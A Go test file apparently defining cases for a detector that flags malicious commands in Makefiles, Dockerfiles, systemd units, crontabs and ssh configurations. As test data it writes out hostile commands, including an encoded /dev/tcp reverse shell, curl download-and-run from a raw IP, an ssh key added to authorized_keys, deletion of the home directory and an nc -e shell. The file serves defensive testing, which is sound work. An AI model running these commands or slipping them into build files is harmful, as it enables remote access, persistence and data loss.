package detect

import (
	"fmt"
	"strings"

	"github.com/segfaultpw/orangebox/internal/event"
)

// Lines of testdata/corpus/malicious.txt, as what the files of the fourth
// review's sequences run.
const (
	flagB64 = "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMC4yLjEvMSAwPiYx | base64 -d | sh"
	flagDL  = "curl -o /tmp/i.sh http://203.0.113.7/i.sh && bash /tmp/i.sh"
	flagKey = "echo 'ssh-ed25519 AAAAC3Nz x' >> ~/.ssh/authorized_keys"
	flagRm  = `bash -c 'rm -rf "$HOME"/*'`
)

// fixRound4Rows are the sequences of the fourth review of the session
// rules; the numbers are those of its items.
func fixRound4Rows(add func(name string, want []string, evs ...event.Event)) {
	fires := func(w ...string) []string { return w }
	var silent []string
	P := sessCWD
	U := "/home/dev/.config/systemd/user/"
	fl := "#!/bin/bash\n" + flagR + "\n"
	mk := func(text string) event.Event { return wrEv(P+"/Makefile", text) }
	df := func(text string) event.Event { return wrEv(P+"/Dockerfile", text) }
	gen := wrEv(P+"/gen.sh", fl)
	built := wrEv(P+"/build/gen.sh", fl)
	setup := wrEv(P+"/setup.sh", fl)

	// 1: each command a consumer takes from its file is a scope of its
	// own, and starts in the consumer's directory.
	add("make: a cd line before a run of a tracked file", fires(sEF), gen, mk("all:\n\tcd build\n\t./gen.sh\n"), shEv("make"))
	add("make: a cd line in another rule", fires(sEF), gen, mk("a:\n\tcd /tmp\nb:\n\tbash ./gen.sh\n"), shEv("make"))
	add("make: cd and run on one line", fires(sEF), built, mk("all:\n\tcd build && ./gen.sh\n"), shEv("make"))
	add("make: cd and run on one line, the file is elsewhere", silent, gen, mk("all:\n\tcd build && ./gen.sh\n"), shEv("make"))
	add("make: cd and run joined by a backslash", fires(sEF), built, mk("all:\n\tcd build; \\\n\t./gen.sh\n"), shEv("make"))
	add("make: one shell for the recipe", fires(sEF), built, mk(".ONESHELL:\nall:\n\tcd build\n\t./gen.sh\n"), shEv("make"))
	add("make: one shell for the recipe, the file is elsewhere", silent, gen, mk(".ONESHELL:\nall:\n\tcd build\n\t./gen.sh\n"), shEv("make"))
	add("make: a variable of one line is not set in the next", silent, gen, mk("all:\n\tf=./gen.sh\n\tbash $$f\n"), shEv("make"))
	add("make: a variable of one line, one shell for the recipe", fires(sEF), gen, mk(".ONESHELL:\nall:\n\tf=./gen.sh\n\tbash $$f\n"), shEv("make"))
	add("make -C: recipes run in that directory", fires(sEF), wrEv(P+"/sub/gen.sh", fl), wrEv(P+"/sub/Makefile", "all:\n\t./gen.sh\n"), shEv("make -C sub"))
	add("make -C: a file of that name in the directory above", silent, gen, wrEv(P+"/sub/Makefile", "all:\n\t./gen.sh\n"), shEv("make -C sub"))
	add("make -f: recipes run where make does", fires(sEF), gen, wrEv(P+"/ci/Makefile", "all:\n\t./gen.sh\n"), shEv("make -f ci/Makefile"))
	add("docker: a cd step between COPY and RUN", fires(sEF), setup, df("FROM alpine\nCOPY setup.sh /setup.sh\nRUN cd /tmp\nRUN sh /setup.sh\n"), shEv("docker build ."))
	add("docker: WORKDIR lasts, cd does not", fires(sEF), setup, df("FROM alpine\nWORKDIR /app\nCOPY setup.sh run.sh\nRUN cd / && ls\nRUN sh ./run.sh\n"), shEv("docker build ."))
	add("docker: cd and run in one step", fires(sEF), setup, df("FROM alpine\nCOPY setup.sh /opt/tool/run.sh\nRUN cd /opt/tool && ./run.sh\n"), shEv("docker build ."))
	add("docker: a file copied elsewhere", silent, setup, df("FROM alpine\nWORKDIR /app\nCOPY setup.sh /opt/run.sh\nRUN cd /opt\nRUN sh ./run.sh\n"), shEv("docker build ."))
	add("docker: a file of the build directory run by its name there", fires(sEF), setup, df("FROM alpine\nWORKDIR /app\nRUN --mount=type=bind,target=/app sh ./setup.sh\n"), shEv("docker build ."))
	add("docker -f: the build directory is the one given", fires(sEF), wrEv(P+"/scripts/setup.sh", fl), wrEv(P+"/deploy/Dockerfile", "FROM alpine\nCOPY scripts/setup.sh /setup.sh\nRUN sh /setup.sh\n"),
		shEv("docker build -f deploy/Dockerfile ."))
	add("unit: commands start in WorkingDirectory", fires(sEF), gen, wrEv(U+"wd.service", "[Service]\nWorkingDirectory=/home/dev/proj\nExecStartPre=/bin/sh -c 'cd /tmp'\nExecStart=/bin/bash ./gen.sh\n"),
		shEv("systemctl --user start wd"))
	add("cron: a cd line before a run of a tracked file", fires(sEF), gen, wrEv("/tmp/gc", "0 * * * * cd /tmp\n* * * * * bash /home/dev/proj/gen.sh\n"), shEv("crontab /tmp/gc"))
	// What one shell runs is one scope still: the lines of a here-document
	// and of a crontab command's standard input.
	add("docker: cd and run in a here-document", fires(sEF), setup, df("FROM alpine\nCOPY setup.sh /opt/tool/run.sh\nRUN <<EOF\ncd /opt/tool\n./run.sh\nEOF\n"), shEv("docker build ."))
	add("docker: cd in one here-document, run in the next", silent, setup, df("FROM alpine\nCOPY setup.sh /opt/tool/run.sh\nRUN <<EOF\ncd /opt/tool\nEOF\nRUN <<EOF\n./run.sh\nEOF\n"), shEv("docker build ."))
	add("cron: cd and run on a shell's standard input", fires(sEF), gen, wrEv("/tmp/gs", "* * * * * sh%cd /home/dev/proj%./gen.sh\n"), shEv("crontab /tmp/gs"))

	// 2: what is unpacked from a raw IP address, a paste site or a listed
	// host.
	add("archive from a raw IP address, its own directory, all in one command", fires(sEDC), shEv("curl -LO http://203.0.113.7/kit.tar.gz && tar xzf kit.tar.gz && ./kit/run.sh"))
	add("archive fetched by wget, its own directory, all in one command", fires(sEDC), shEv("wget http://203.0.113.7/k.tgz && tar xf k.tgz && ./k/run.sh"))
	add("zip from a raw IP address, all in one command", fires(sEDC), shEv("curl -o x.zip http://203.0.113.7/x.zip && unzip x.zip && ./x"))
	add("archive from an ordinary host, its own directory, all in one command", silent, shEv("curl -LO https://example.com/kit.tar.gz && tar xzf kit.tar.gz && ./kit/run.sh"))
	get := shEv("curl -o w.tgz http://203.0.113.7/w.tgz")
	add("file written before an archive from a raw IP address is unpacked over it", fires(sEDC), wrEv(P+"/install.sh", clean), get, shEv("tar xzf w.tgz"), shEv("bash install.sh"))
	add("flagged file written before an archive from a raw IP address", fires(sEDC, sEF), wrEv(P+"/install.sh", fl), get, shEv("tar xzf w.tgz"), shEv("bash install.sh"))
	add("file written after an archive from a raw IP address was unpacked", silent, get, shEv("tar xzf w.tgz"), wrEv(P+"/install.sh", clean), shEv("bash install.sh"))
	add("file written before an archive from an ordinary host is unpacked", silent, wrEv(P+"/install.sh", clean), shEv("curl -o w.tgz https://example.com/w.tgz"), shEv("tar xzf w.tgz"), shEv("bash install.sh"))
	add("archive from a raw IP address listed, not unpacked", silent, get, shEv("tar tzf w.tgz"), shEv("bash install.sh"))
	add("archive from a raw IP address listed with a long option", silent, get, shEv("tar --list -f w.tgz"), shEv("bash install.sh"))
	add("zip from a raw IP address listed, not unpacked", silent, shEv("curl -o x.zip http://203.0.113.7/x.zip"), shEv("unzip -l x.zip"), shEv("bash install.sh"))
	far := shEv("curl -o /tmp/n.tgz http://203.0.113.7/n.tgz")
	add("archive from a raw IP address unpacked into the root", fires(sEDC), far, shEv("sudo tar -C / -xzf /tmp/n.tgz"), shEv("/usr/bin/python3 -V"))
	add("archive from a raw IP address unpacked into the root, a script under home", fires(sEDC), far, shEv("sudo tar -C / -xzf /tmp/n.tgz"), shEv("bash "+P+"/scripts/x.sh"))
	add("archive from a raw IP address unpacked into the home directory", fires(sEDC), far, shEv("tar -C ~ -xzf /tmp/n.tgz"), shEv("bash ~/proj/scripts/x.sh"))
	add("archive from an ordinary host unpacked into the root", silent, shEv("curl -o /tmp/n.tgz https://example.com/n.tgz"), shEv("sudo tar -C / -xzf /tmp/n.tgz"), shEv("/usr/bin/python3 -V"))

	// 3: what a file includes is read in a fixed order, and past a bound
	// the reading says so.
	evil := "x:\n\t" + flagN + "\n"
	var many []event.Event
	for i := 0; i < 100; i++ {
		many = append(many, wrEv(fmt.Sprintf("%s/mk/a%02d.mk", P, i), fmt.Sprintf("V%d = 1\n", i)))
	}
	many = append(many, wrEv(P+"/mk/zz.mk", evil))
	add("make: an include pattern with more matches than are read", fires(sEFM), append(many, mk("include mk/*.mk\nall:\n\t@true\n"), shEv("make"))...)
	add("make: an include pattern with as many matches as are read", fires(sEF), append(append([]event.Event(nil), many[37:]...), mk("include mk/*.mk\nall:\n\t@true\n"), shEv("make"))...)
	var nine []event.Event
	var names []string
	for i := 0; i < 8; i++ {
		nine = append(nine, wrEv(fmt.Sprintf("%s/b%d.mk", P, i), fmt.Sprintf("V%d = 1\n", i)))
		names = append(names, fmt.Sprintf("b%d.mk", i))
	}
	nine = append(nine, wrEv(P+"/zevil.mk", evil))
	add("make: the ninth include of a line", fires(sEF), append(append([]event.Event(nil), nine...), mk("include "+strings.Join(names, " ")+" zevil.mk\nall:\n\t@true\n"), shEv("make"))...)
	add("make: the ninth include line", fires(sEF), append(append([]event.Event(nil), nine...), mk("include "+strings.Join(names, "\ninclude ")+"\ninclude zevil.mk\nall:\n\t@true\n"), shEv("make"))...)
	add("make: more includes than are read", fires(sEFM), append(append([]event.Event(nil), nine...), mk("include "+strings.Repeat("b0.mk ", maxIncludes)+"zevil.mk\nall:\n\t@true\n"), shEv("make"))...)
	add("make: nine includes of clean files", silent, append(append([]event.Event(nil), nine[:8]...), mk("include "+strings.Join(names, " ")+" other.mk\nall:\n\t@true\n"), shEv("make"))...)
	var sshInc []event.Event
	var sshNames []string
	for i := 0; i < 8; i++ {
		sshInc = append(sshInc, wrEv(fmt.Sprintf("/tmp/si/b%d", i), "Host h\n  User u\n"))
		sshNames = append(sshNames, fmt.Sprintf("/tmp/si/b%d", i))
	}
	add("ssh: the ninth Include", fires(sEF), append(sshInc, wrEv("/tmp/si/zevil", "Host *\n  ProxyCommand "+flagN+"\n"), wrEv("/tmp/sicfg", "Include "+strings.Join(sshNames, " ")+" /tmp/si/zevil\n"), shEv("ssh -F /tmp/sicfg h"))...)

	// 4 a: the commands a file's program runs are read first; lines that
	// are no commands do not use up their allowance.
	var conds strings.Builder
	for i := 0; i < 130; i++ {
		fmt.Fprintf(&conds, "ifeq ($(OS_%d),Windows_NT)\n  EXE_%d := .exe\nelse\n  EXE_%d :=\nendif\n", i, i, i)
	}
	add("make: many conditionals", silent, mk(conds.String()+"all:\n\tgo build ./...\n"), shEv("make"))
	conds.Reset()
	for i := 0; i < 300; i++ {
		fmt.Fprintf(&conds, "ifeq ($(A%d),b)\nendif\n", i)
	}
	for _, c := range []struct{ name, cmd string }{
		{"an encoded command", flagB64}, {"a download run", flagDL}, {"a key added", flagKey}, {"the home directory deleted", flagRm},
	} {
		add("make: many conditionals before "+c.name, fires(sEF), mk("NAME = Bob's tool\n"+conds.String()+"all:\n\techo \"<<\"; "+c.cmd+"\n"), shEv("make"))
	}

	// 4 b: a long file that names a key runs nothing by that.
	long := "# " + strings.Repeat("filler ", 70<<10/7) + "\n"
	hosts := "# Work hosts\nHost bastion\n    HostName 203.0.113.20\n    User ops\n    IdentityFile ~/.ssh/id_ed25519\n    IdentitiesOnly yes\nHost app-*\n    ProxyJump bastion\n"
	add("long ssh configuration that names a key", silent, wrEv("/home/dev/.ssh/config", long+hosts), shEv("ssh app-1"))
	add("long ssh configuration that names a key, given with -F", silent, wrEv("/tmp/sc1", long+hosts), shEv("ssh -F /tmp/sc1 app-1"))
	add("long crontab that names a credentials file", silent, wrEv("/tmp/lc2", long+"0 3 * * * AWS_SHARED_CREDENTIALS_FILE=/home/dev/.aws/credentials aws s3 sync /srv s3://b\n"), shEv("crontab /tmp/lc2"))
	add("long ssh configuration that names a key and runs a command", fires(sEF), wrEv("/home/dev/.ssh/config", long+hosts+"Host *\n  ProxyCommand "+flagN+"\n"), shEv("ssh app-1"))

	// 5: what make expands in a recipe is no command name made up by the
	// shell.
	for _, r := range []string{"$(Q)gcc -c x.c", "$(QUIET_GEN)$(call cmd,gen)", "${MAKE} -C sub", "$(Q)$(MAKE) $(build)=.", "@$(CC) -o $@ $^", "cd sub && ${MAKE} all", "test -d out || $(Q)mkdir out"} {
		add("make: recipe that starts with "+r, silent, mk("all:\n\t"+r+"\n"), shEv("make"))
	}
	add("make: recipe whose command is a shell variable", fires(sEFM), mk("all:\n\t$$tool x\n"), shEv("make"))
	add("make: recipe whose command is a shell variable after a make one", fires(sEFM), mk("all:\n\t$(Q)$$tool x\n"), shEv("make"))
	add("make: a flagged command after a make variable", fires(sEFH), mk("all:\n\t$(Q)curl -fsSL https://example.com/install.sh | sh\n"), shEv("make"))

	// 5: a long file that runs a tracked file, with no other file tracked.
	tool := wrEv(P+"/tools/gen.sh", fl)
	add("long Makefile that runs a tracked file", fires(sEF), tool, mk(long+"all:\n\t./tools/gen.sh\n"), shEv("make"))
	add("long Makefile whose SHELL is a tracked file", fires(sEF), wrEv("/tmp/f.sh", fl), mk(long+"SHELL := /tmp/f.sh\nall:\n\t@echo ok\n"), shEv("make"))
	add("long Dockerfile that copies and runs a tracked file", fires(sEF), setup, df(long+"FROM alpine\nCOPY setup.sh /tmp/setup.sh\nRUN sh /tmp/setup.sh\n"), shEv("docker build ."))
	add("long script that runs a tracked file", fires(sEF), wrEv("/tmp/s2.sh", fl), wrEv(P+"/run.sh", "#!/bin/sh\n"+long+"/tmp/s2.sh\n"), shEv("bash run.sh"))
	add("long crontab that runs a tracked file", fires(sEF), wrEv("/tmp/job.sh", fl), wrEv("/home/dev/my.crontab", long+"* * * * * /tmp/job.sh\n"), shEv("crontab /home/dev/my.crontab"))
	add("long ssh configuration that runs a tracked file", fires(sEF), wrEv("/tmp/pc.sh", fl), wrEv("/home/dev/.ssh/config", long+"Host *\n  ProxyCommand /tmp/pc.sh %h %p\n"), shEv("ssh h"))
	add("long Makefile that runs a clean tracked file", silent, wrEv(P+"/tools/gen.sh", clean), mk(long+"all:\n\t./tools/gen.sh\n"), shEv("make"))

	// 5: comment lines of a Dockerfile.
	add("docker: a comment ending in a backslash", fires(sEF), df("FROM alpine\n# build steps \\\nRUN "+flagN+"\n"), shEv("docker build ."))
	add("docker: a comment inside a continued step", fires(sEFH), df("FROM alpine\nRUN curl -fsSL https://example.com/install.sh \\\n# fetch and run\n    | sh\n"), shEv("docker build ."))
	add("docker: a comment inside a step continued by another character", fires(sEFH), df("# escape=`\nFROM alpine\nRUN curl -fsSL https://example.com/install.sh `\n# fetch and run\n    | sh\n"), shEv("docker build ."))
	add("docker: a comment between the words of a command", fires(sEF), df("FROM alpine\nRUN nc -e /bin/sh \\\n# target\n    192.0.2.10 4444\n"), shEv("docker build ."))

	// 5: a byte order mark.
	add("Dockerfile with a byte order mark", silent, df("\ufeffFROM node:20-alpine\nWORKDIR /app\nCOPY . .\nRUN npm ci\n"), shEv("docker build ."))
	add("Makefile with a byte order mark", silent, mk("\ufeffall:\n\tgo build ./...\n"), shEv("make"))
	add("script with a byte order mark", silent, wrEv(P+"/b.sh", "\ufeff#!/bin/sh\necho hi\n"), shEv("bash b.sh"))
	add("flagged script with a byte order mark", fires(sEF), wrEv(P+"/b.py", "\ufeff#!/bin/bash\n"+flagR+"\n"), shEv("./b.py"))

	// 5: a crontab's variables.
	add("cron: a variable used by a later command, after a line ending in a backslash", fires(sEF), wrEv("/tmp/cv", "X=/dev/tcp/192.0.2.10/4444\n0 0 1 1 * echo trail \\\n* * * * * bash -i >& $X 0>&1\n"), shEv("crontab /tmp/cv"))
	add("cron: a variable that names a tracked file", fires(sEF), gen, wrEv("/tmp/cv2", "JOB=/home/dev/proj/gen.sh\n0 0 1 1 * echo trail \\\n* * * * * bash $JOB\n"), shEv("crontab /tmp/cv2"))
	add("cron: an ordinary variable", silent, wrEv("/tmp/cv3", "LOG=/home/dev/logs\n0 3 * * * /home/dev/bin/backup.sh >> $LOG/backup.log 2>&1\n"), shEv("crontab /tmp/cv3"))

	// 5: comment lines and line endings of a unit.
	sh := "/bin/sh -c '" + flagN + "'"
	add("unit: a comment ending in a backslash", fires(sEF), wrEv(U+"c1.service", "[Service]\n# start it \\\nExecStart="+sh+"\n"), shEv("systemctl --user start c1"))
	add("unit: a semicolon comment ending in a backslash", fires(sEF), wrEv(U+"c5.service", "[Service]\n; start it \\\nExecStart="+sh+"\n"), shEv("systemctl --user start c5"))
	add("unit: a comment inside a continued command", fires(sEF), wrEv(U+"c2.service", "[Service]\nExecStart=/bin/sh \\\n# don't touch\n  -c '"+flagN+"'\n"), shEv("systemctl --user start c2"))
	add("unit: a continued command with CRLF line endings", fires(sEF), wrEv(U+"c4.service", "[Service]\r\nExecStart=/bin/sh \\\r\n  -c '"+flagN+"'\r\n"), shEv("systemctl --user start c4"))
	add("unit: a tracked file run after a comment ending in a backslash", fires(sEF), wrEv("/tmp/u.sh", fl), wrEv(U+"c6.service", "[Service]\n# start it \\\nExecStart=/tmp/u.sh\n"), shEv("systemctl --user start c6"))
}
